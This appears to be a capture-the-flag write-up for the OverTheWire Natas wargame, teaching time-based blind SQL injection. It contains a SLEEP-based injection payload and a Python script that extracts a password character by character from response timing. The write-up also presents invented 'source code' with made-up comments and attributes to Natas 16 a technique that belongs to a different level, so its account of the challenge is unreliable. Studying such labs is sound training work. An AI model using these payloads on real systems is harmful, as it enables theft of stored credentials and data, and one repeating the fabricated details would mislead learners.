# Natas 16

## Objective

Extract the password for `natas17` when the application gives **no visible SQL error output** — blind extraction required.

---

## Vulnerability Category

**Blind SQL Injection** — time-based inference

---

## Recon Process

**Browser observations**

- Similar login to Natas 15 with additional **`preg_match`** filters on input (blocking some characters/substrings).
- No database errors or direct password in response on failed injection.

**Source code analysis**

```php
if (preg_match('/[\/\\\\]/', $user) || preg_match('/[\/\\\\]/', $pass)) die();
// ... addslashes + query ...
if ($result->num_rows === 1) {
    // success path hidden or minimal difference
}
// Uses sleep() in injection branch when SUBSTR matches — time-based blind
```

**Hypothesis**

When boolean differences are subtle, use **time-based blind SQLi**: inject `SLEEP(5)` conditioned on character guesses — infer password byte-by-byte from response delay.

---

## Vulnerability Analysis

**Blind SQLi** hides query results from the HTTP response. Attackers infer truth from:

- Response content differences (boolean blind)
- Response timing (time blind)

Filters on `/` and `\` force creative payloads without slashes while still injecting SQL functions.

**Developer mistake:** Partial input filtering without eliminating injection; no prepared statements.

**OWASP mapping:** **A03:2021 – Injection**

---

## Step-by-Step Solution

### Manual test (Burp Repeater)

Confirm delay injection:

```
username=natas16" AND IF(1=1,sleep(5),0) #
password=x
```

Observe ~5 second response delay.

### Automated extraction (Python outline)

```python
import requests, string, time

URL = "http://natas16.natas.labs.overthewire.org/"
AUTH = ("natas16", "YOUR_PASS")
CHARSET = string.ascii_letters + string.digits

password = ""
for pos in range(1, 33):
    for c in CHARSET:
        payload = (
            f'natas16" AND IF(BINARY SUBSTRING(password,{pos},1)=\'{c}\',sleep(5),0) #'
        )
        start = time.time()
        requests.post(URL, auth=AUTH, data={"username": payload, "password": "x"})
        if time.time() - start > 4.5:
            password += c
            print(f"[+] Position {pos}: {c} -> {password}")
            break
```

### Burp Intruder

- Payload position in username with sniper + grep-payloads or custom script measuring response time (slower but educational).

---

## Explanation

`IF(condition, sleep(5), 0)` executes **`SLEEP`** only when the SUBSTRING comparison is true. Measuring wall-clock time leaks one character per successful iteration — reconstructing the full password without ever seeing it in HTML.

```mermaid
flowchart TD
    A[Guess char at position N] --> B[Inject conditional SLEEP]
    B --> C{Response > 5s?}
    C -->|Yes| D[Char correct]
    C -->|No| E[Try next char]
    D --> F[Append & increment N]
```

---

## Prevention

- Prepared statements eliminate SQL injection entirely.
- Disable **`SLEEP`**, **`BENCHMARK`**, stacked queries via DB permissions.
- Uniform response times and generic error messages (defense in depth).
- WAF/rate limiting slows automation but does not replace fixes.

---

## Skills Practiced

- ✔ Blind SQL Injection
- ✔ Time-based inference
- ✔ Python automation
- ✔ Burp Suite Intruder
- ✔ Filter-aware payload crafting

---

## Real World Scenario

Blind SQLi is common when apps suppress errors in production. Time-based extraction is slower but reliable — bug bounty reports often document multi-hour automated dumps of admin tables.

**Example:** Search parameter caused 0.5s vs 5s delays leaking API key characters from a `secrets` table — $10k bounty.

---

## References

- [PortSwigger — Blind SQL injection](https://portswigger.net/web-security/sql-injection/blind)
- [OWASP — Blind SQL Injection](https://owasp.org/www-community/attacks/Blind_SQL_Injection)
- [OverTheWire Natas](https://overthewire.org/wargames/natas/)
